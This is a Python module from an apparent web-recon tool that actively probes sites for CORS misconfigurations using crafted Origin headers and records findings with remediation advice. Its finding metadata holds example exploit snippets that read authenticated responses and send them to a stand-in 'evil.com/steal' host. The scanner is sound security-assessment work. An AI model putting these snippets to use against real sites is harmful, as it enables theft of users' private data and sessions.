"""
CORS misconfiguration scanner for WebRipper Recon.

Sends active HTTP requests with crafted Origin headers to detect
dangerous CORS configurations that allow cross-origin data theft.
"""

from __future__ import annotations

import asyncio
import time
from typing import Dict, List, Optional
from urllib.parse import urlparse

import aiohttp

from .base import BaseScanner
from ..models import Finding, ScanResult, Severity


class CORSScanner(BaseScanner):
    """Probes for CORS misconfigurations via active Origin header testing."""

    @property
    def name(self) -> str:
        return "cors"

    @property
    def description(self) -> str:
        return "Tests for CORS misconfigurations that allow cross-origin data theft"

    def scan(self) -> ScanResult:
        start = time.time()
        parsed = urlparse(self._settings.url)
        scheme = (parsed.scheme or "https").lower()
        base = f"{scheme}://{parsed.netloc}" if parsed.netloc else ""
        host = parsed.hostname or parsed.netloc

        if not base or not host:
            self._log("No target URL/host to test for CORS")
            return self._build_result(start, target=self._settings.url)

        self._log(f"Testing CORS configuration on {base}")

        try:
            self._run_coro_sync(self._test_cors(base, host, scheme=scheme))
        except Exception as exc:
            self._log(f"CORS test error: {exc}")

        self._log(f"CORS scan complete: {len(self._findings)} findings")
        return self._build_result(start, target=base)

    async def _test_cors(self, base_url: str, host: str, scheme: Optional[str] = None) -> None:
        timeout_val = float(getattr(self._settings, "timeout", 30) or 30)
        timeout = aiohttp.ClientTimeout(total=timeout_val)
        delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
        connector = aiohttp.TCPConnector(ssl=False)
        headers = self._build_headers()
        proxy = self._get_proxy()

        parsed_base = urlparse(base_url)
        effective_scheme = (scheme or parsed_base.scheme or "https").lower()
        target_url = (self._settings.url or "").split("#")[0]

        urls_to_test: List[str] = []
        seen_norm: set = set()

        def _norm_key(u: str) -> str:
            return u.rstrip("/")

        if target_url:
            tp = urlparse(target_url)
            if tp.scheme.lower() in ("http", "https") and tp.netloc == parsed_base.netloc:
                urls_to_test.append(target_url)
                seen_norm.add(_norm_key(target_url))
        if _norm_key(base_url) not in seen_norm:
            urls_to_test.append(base_url)
            seen_norm.add(_norm_key(base_url))

        _static_exts = (
            ".js", ".mjs", ".cjs", ".css", ".map",
            ".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".ico", ".avif",
            ".woff", ".woff2", ".ttf", ".eot", ".otf",
            ".pdf", ".zip", ".tar", ".gz", ".mp4", ".mp3", ".webm",
        )
        _api_hints = ("/api", "/v1", "/v2", "/v3", "/graphql", "/rest", "/oauth", "/auth", "/user", "/data", ".json")
        max_cors_urls = 10

        priority_candidates: List[str] = []
        general_candidates: List[str] = []

        def _consider_candidate(raw_u: object, content_type: str = "", force_priority: bool = False) -> None:
            if not isinstance(raw_u, str) or not raw_u:
                return
            u = raw_u.split("?")[0].split("#")[0]
            up = urlparse(u)
            if up.scheme.lower() not in ("http", "https") or up.netloc != parsed_base.netloc:
                return
            nk = _norm_key(u)
            if nk in seen_norm:
                return
            path_l = (up.path or "").lower()
            ct_l = (content_type or "").lower()
            if any(path_l.endswith(ext) for ext in _static_exts):
                return
            is_api = force_priority or ("json" in ct_l) or any(h in path_l for h in _api_hints)
            if is_api:
                if u not in priority_candidates:
                    priority_candidates.append(u)
            else:
                if u not in general_candidates:
                    general_candidates.append(u)

        captured = getattr(self._report, "captured_requests", None) or []
        for req in captured:
            if isinstance(req, dict):
                _consider_candidate(req.get("url"), force_priority=True)

        files = getattr(self._report, "files", None) or getattr(self._report, "downloaded_files", None) or []
        for f in files:
            if getattr(f, "error", ""):
                continue
            _consider_candidate(
                getattr(f, "url", ""),
                content_type=getattr(f, "content_type", "") or "",
            )

        pages = getattr(self._report, "pages", None) or []
        for p in pages:
            _consider_candidate(p)

        for cand in priority_candidates + general_candidates:
            if len(urls_to_test) >= max_cors_urls:
                break
            nk = _norm_key(cand)
            if nk not in seen_norm:
                seen_norm.add(nk)
                urls_to_test.append(cand)

        async with aiohttp.ClientSession(
            timeout=timeout,
            connector=connector,
            headers=headers,
            max_line_size=131072,
            max_field_size=131072,
        ) as session:
            for idx, test_url in enumerate(urls_to_test):
                if idx > 0 and delay > 0:
                    await asyncio.sleep(delay)

                # Test 1: Arbitrary origin reflection (also checks wildcard + credentials)
                arbitrary_matched = await self._test_origin(
                    session, test_url, "https://evil-attacker.com", proxy, host, probe_type="arbitrary"
                )

                # Test 2: Null origin
                if delay > 0:
                    await asyncio.sleep(delay)
                await self._test_origin(
                    session, test_url, "null", proxy, host, probe_type="null"
                )

                # Short-circuit subdomain/prefix tests if arbitrary Origin is already reflected
                if arbitrary_matched:
                    continue

                # Test 3: Subdomain of target
                if delay > 0:
                    await asyncio.sleep(delay)
                await self._test_origin(
                    session, test_url, f"{effective_scheme}://evil.{host}", proxy, host, probe_type="subdomain"
                )

                # Test 4: Prefix match bypass
                if delay > 0:
                    await asyncio.sleep(delay)
                await self._test_origin(
                    session, test_url, f"{effective_scheme}://{host}.evil.com", proxy, host, probe_type="prefix"
                )

    async def _test_origin(
        self, session: aiohttp.ClientSession,
        url: str, origin: str, proxy: Optional[str], host: str,
        probe_type: str = "",
    ) -> bool:
        try:
            test_headers = {"Origin": origin}
            async with session.get(url, headers=test_headers, proxy=proxy) as resp:
                acao = resp.headers.get("Access-Control-Allow-Origin", "")
                acac = resp.headers.get("Access-Control-Allow-Credentials", "")

                if not acao:
                    return False

                if not probe_type:
                    if origin == "null":
                        probe_type = "null"
                    elif origin == "https://evil-attacker.com":
                        probe_type = "arbitrary"
                    elif origin.endswith(".evil.com"):
                        probe_type = "prefix"
                    elif "://evil." in origin:
                        probe_type = "subdomain"

                if probe_type == "null" and acao == "null":
                    self._add_finding(Finding(
                        severity=Severity.HIGH,
                        category="cors",
                        title="CORS allows null Origin",
                        description="Server accepts 'null' as a valid origin, exploitable from sandboxed iframes.",
                        evidence=f"Origin: null → ACAO: {acao}, ACAC: {acac}",
                        url=url,
                        remediation="Never whitelist 'null' as an allowed origin. Remove null from CORS configuration.",
                        metadata={
                            "exploit": (
                                "An attacker creates a sandboxed iframe: <iframe sandbox='allow-scripts' "
                                "src='data:text/html,<script>fetch(\"TARGET\",{credentials:\"include\"})"
                                ".then(r=>r.text()).then(d=>navigator.sendBeacon(\"https://evil.com/steal\",d))"
                                "</script>'> — The iframe's origin is 'null', which the server accepts. "
                                "The attacker reads the victim's authenticated data."
                            ),
                            "impact": "Cross-origin data theft, session hijacking, account information leakage",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~5 minutes",
                        },
                    ))
                    return True

                elif probe_type == "arbitrary" and acao == origin:
                    sev = Severity.CRITICAL if acac.lower() == "true" else Severity.HIGH
                    self._add_finding(Finding(
                        severity=sev,
                        category="cors",
                        title="CORS reflects arbitrary Origin",
                        description="Server echoes back any Origin in Access-Control-Allow-Origin, allowing any website to read responses.",
                        evidence=f"Origin: {origin} → ACAO: {acao}, ACAC: {acac}",
                        url=url,
                        remediation="Configure CORS to allow only specific trusted origins. Never reflect the Origin header blindly.",
                        metadata={
                            "exploit": (
                                "Attacker hosts evil.com with: fetch('TARGET/api/user/profile', "
                                "{credentials:'include'}).then(r=>r.json()).then(data=>"
                                "fetch('https://evil.com/steal',{method:'POST',body:JSON.stringify(data)})). "
                                "When a logged-in victim visits evil.com, the script makes authenticated requests "
                                "to the target and reads the full response — stealing private user data, tokens, "
                                "and session information."
                            ),
                            "impact": "Full cross-origin data theft — equivalent to XSS. Attacker reads any authenticated API response.",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~5 minutes",
                        },
                    ))
                    return True

                elif probe_type == "subdomain" and acao == origin:
                    self._add_finding(Finding(
                        severity=Severity.HIGH,
                        category="cors",
                        title="CORS trusts arbitrary subdomains",
                        description=f"Server accepts subdomain {origin} as trusted origin.",
                        evidence=f"Origin: {origin} → ACAO: {acao}",
                        url=url,
                        remediation="Validate the full origin against an allowlist, not just the domain suffix.",
                        metadata={
                            "exploit": (
                                "If ANY subdomain has an XSS vulnerability or can be taken over, the attacker "
                                "uses it to make cross-origin requests to the main app. Even a forgotten "
                                "old-blog.target.com with a WordPress XSS becomes a full data-theft vector."
                            ),
                            "impact": "Cross-origin data theft via subdomain compromise",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~15 minutes (requires subdomain XSS)",
                        },
                    ))
                    return True

                elif probe_type == "prefix" and acao == origin:
                    self._add_finding(Finding(
                        severity=Severity.HIGH,
                        category="cors",
                        title="CORS prefix bypass — trusts target.com.evil.com",
                        description="Server validates origin by prefix match, allowing attacker-controlled domains.",
                        evidence=f"Origin: {origin} → ACAO: {acao}",
                        url=url,
                        remediation="Use exact origin matching, not string prefix/suffix matching.",
                        metadata={
                            "exploit": (
                                "Attacker registers targetsite.com.evil.com. The server's regex matches "
                                "it as a 'trusted' origin because it starts with the target domain. "
                                "The attacker then reads authenticated responses from the real site."
                            ),
                            "impact": "Cross-origin data theft via domain confusion",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~10 minutes",
                        },
                    ))
                    return True

                # Check wildcard once per URL (consolidated with credentials check)
                if acao == "*" and probe_type == "arbitrary":
                    has_creds = acac.lower() == "true"
                    sev = Severity.HIGH if has_creds else Severity.MEDIUM
                    title_suffix = " with credentials enabled" if has_creds else ""
                    self._add_finding(Finding(
                        severity=sev,
                        category="cors",
                        title=f"CORS wildcard (*){title_suffix} allows any origin: {urlparse(url).path or '/'}",
                        description=(
                            "Access-Control-Allow-Origin is set to *, allowing any website to read responses."
                            + (" Also enables Access-Control-Allow-Credentials, which is an invalid spec combination indicating broken CORS logic." if has_creds else "")
                        ),
                        evidence=f"ACAO: * (credentials: {acac})",
                        url=url,
                        remediation="Restrict CORS to specific trusted origins instead of using wildcard. Never combine wildcard ACAO with Allow-Credentials.",
                        metadata={
                            "exploit": (
                                "Any website can make requests and read responses. If the endpoint returns "
                                "non-public data, it's exposed. Note: browsers block credentials with wildcard, "
                                "so this is mainly a risk for APIs that don't require authentication."
                            ),
                            "impact": "Public data exposure to any origin. Lower risk if no sensitive data in responses.",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~2 minutes",
                        },
                    ))

        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            pass
        return False
